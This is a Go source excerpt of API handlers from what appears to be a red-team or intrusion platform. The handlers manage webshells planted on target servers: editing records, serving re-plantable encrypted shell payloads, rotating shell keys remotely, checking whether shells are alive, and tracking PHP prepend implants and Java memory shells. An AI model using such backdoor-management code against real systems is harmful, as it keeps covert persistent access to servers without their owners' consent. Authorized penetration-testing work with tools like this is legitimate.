			writeErr(w, 400, err.Error()+"；同一地址只应保留一条记录，请编辑壳 #"+strconv.FormatInt(taken.Existing.ID, 10)+" 或换一个落地路径")
			return
		}
		code := 500
		if badRequest {
			code = 400
		}
		writeErr(w, code, err.Error())
		return
	}
	writeJSON(w, 201, shell)
}

// updateWebshell edits a webshell record.
func (s *Server) updateWebshell(w http.ResponseWriter, r *http.Request) {
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "无效的 webshell ID")
		return
	}
	r.Body = http.MaxBytesReader(w, r.Body, 1<<20)
	var req db.WebshellInput
	if err := decode(r, &req); err != nil {
		writeErr(w, 400, "请求格式错误")
		return
	}
	pg := s.pg(w)
	if pg == nil {
		return
	}
	existing, err := pg.GetWebshell(id)
	if err != nil {
		writeErr(w, 404, "webshell 不存在")
		return
	}
	if reason, allowed := shellAllowed(pg, req.URL); !allowed {
		writeErr(w, 400, "webshell 地址命中资产拦截规则，已拒绝："+reason)
		return
	}
	if strings.EqualFold(existing.Source, "php_prepend") &&
		strings.TrimSpace(req.URL) != strings.TrimSpace(existing.URL) {
		writeErr(w, 400, "半持久化 webshell 的地址由部署时的 prepend 配置决定，不能直接修改；请撤销落地物后重新部署")
		return
	}
	// v2 shells carry their key inside the payload; a request password would
	// only add a meaningless plaintext credential to the record.
	if existing.Protocol == scanner.ShellProtocolV2 {
		req.Password = ""
	}
	if err := pg.UpdateWebshell(id, req); err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	shell, err := pg.GetWebshell(id)
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	// The endpoint may have changed: close the old ledger entry and register
	// the new one so the port audit never points at a stale URL.
	if s.resourceMgr != nil {
		s.releaseWebshellResource(id, "webshell 地址变更")
		s.registerWebshellResource(shell, req.URL, "")
	}
	writeJSON(w, 200, shell)
}

// webshellPayload returns the deployable encrypted source for a v2 shell so an
// operator can re-plant or verify it. Legacy shells have no generated source
// beyond a trivial eval stub and are rejected.
func (s *Server) webshellPayload(w http.ResponseWriter, r *http.Request) {
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "无效的 webshell ID")
		return
	}
	pg := s.pg(w)
	if pg == nil {
		return
	}
	shell, err := pg.GetWebshell(id)
	if err != nil {
		writeErr(w, 404, "webshell 不存在")
		return
	}
	payload, err := s.renderShellPayloadFor(shell)
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	w.Header().Set("Cache-Control", "no-store")
	writeJSON(w, 200, map[string]any{
		"filename": payload.Filename,
		"content":  payload.Content,
		"sha256":   payload.SHA256,
		"carrier":  payload.Carrier,
		"protocol": payload.Protocol,
	})
}

// rotateWebshellKey sends an authenticated rotation command with the old key,
// verifies the new-key ack, then stores the new secret. The response includes a
// freshly rendered payload with the same carrier in case the operator needs to
// re-upload the file too (PHP also rewrites itself in place).
func (s *Server) rotateWebshellKey(w http.ResponseWriter, r *http.Request) {
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "无效的 webshell ID")
		return
	}
	pg := s.pg(w)
	if pg == nil {
		return
	}
	shell, err := pg.GetWebshell(id)
	if err != nil {
		writeErr(w, 404, "webshell 不存在")
		return
	}
	if !strings.EqualFold(shell.Protocol, scanner.ShellProtocolV2) {
		writeErr(w, 400, "只有加密 v2 webshell 支持密钥轮换")
		return
	}
	if strings.TrimSpace(shell.URL) == "" {
		writeErr(w, 400, "该 webshell 没有可用地址")
		return
	}
	if reason, allowed := shellAllowed(pg, shell.URL); !allowed {
		writeErr(w, 400, "webshell 地址命中资产拦截规则，已拒绝："+reason)
		return
	}
	payload, err := s.shellPayloadFor(shell)
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	newKey, err := scanner.GenerateShellKey()
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	client := scanner.NewDeepClient(20 * time.Second)
	if err := scanner.RotateShellKey(s.ctx, client, shell.URL, payload, newKey); err != nil {
		_ = pg.UpdateWebshellState(shell.ID, "dead", "", "密钥轮换失败: "+err.Error())
		writeErr(w, 502, "密钥轮换失败: "+err.Error())
		return
	}
	sealed, err := sealShellSecret(s.jwtKey, scanner.EncodeShellKey(newKey))
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	keyVersion := shell.KeyVersion + 1
	if err := pg.UpdateWebshellSecret(shell.ID, sealed, shell.Carrier, shell.PayloadSHA256, keyVersion); err != nil {
		writeErr(w, 500, "新密钥已生效但写入数据库失败: "+err.Error())
		return
	}
	_ = pg.UpdateWebshellState(shell.ID, "alive", "", "密钥已轮换到 v"+strconv.Itoa(keyVersion))
	resp := map[string]any{"ok": true, "key_version": keyVersion}
	if updated, gerr := pg.GetWebshell(shell.ID); gerr == nil {
		if rendered, rerr := s.renderShellPayloadFor(updated); rerr == nil {
			resp["payload"] = rendered.Content
			resp["filename"] = rendered.Filename
			resp["sha256"] = rendered.SHA256
		}
	}
	w.Header().Set("Cache-Control", "no-store")
	writeJSON(w, 200, resp)
}
func (s *Server) deleteWebshell(w http.ResponseWriter, r *http.Request) {
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "无效的 webshell ID")
		return
	}
	pg := s.pg(w)
	if pg == nil {
		return
	}
	if n, err := pg.CountJavaMemshellsByWebshell(id); err != nil {
		writeErr(w, 500, err.Error())
		return
	} else if n > 0 {
		writeErr(w, 409, fmt.Sprintf("该 webshell 还有 %d 个内存马记录，请先在内存马列表移除（或强制清理记录）后再删除", n))
		return
	}
	if arts, err := pg.ListActivePHPPersistArtifactsByWebshell(id); err != nil {
		writeErr(w, 500, err.Error())
		return
	} else if len(arts) > 0 {
		writeErr(w, 409, fmt.Sprintf("该 webshell 仍被 %d 个 PHP 半持久化落地物引用，请先在落地物台账撤销后再删除", len(arts)))
		return
	}
	ok2, err := pg.DeleteWebshell(id)
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	if !ok2 {
		writeErr(w, 404, "webshell 不存在")
		return
	}
	s.releaseWebshellResource(id, "webshell 已删除")
	writeJSON(w, 200, map[string]any{"ok": true})
}

// checkWebshell probes whether a webshell still answers.
func (s *Server) checkWebshell(w http.ResponseWriter, r *http.Request) {
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "无效的 webshell ID")
		return
	}
	pg := s.pg(w)
	if pg == nil {
		return
	}
	shell, err := pg.GetWebshell(id)
	if err != nil {
		writeErr(w, 404, "webshell 不存在")
		return
	}
	if strings.TrimSpace(shell.URL) == "" {
		writeErr(w, 400, "该 webshell 没有可用地址")
		return
	}
	if reason, allowed := shellAllowed(pg, shell.URL); !allowed {
		writeErr(w, 400, "webshell 地址命中资产拦截规则，已拒绝："+reason)
		return
	}
	payload, err := s.shellPayloadFor(shell)
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	client := scanner.NewDeepClient(15 * time.Second)
	alive, note := scanner.CheckShellAlive(s.ctx, client, shell.URL, payload)
	status := "dead"
	if alive {
		status = "alive"
	}
	if err := pg.UpdateWebshellState(shell.ID, status, "", note); err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"alive": alive, "status": status, "note": note})
}

// execWebshellCommand lives in shell_terminal.go: it shares the virtual
// terminal semantics (cwd / exit code / bounded wait) with memory-horse exec.
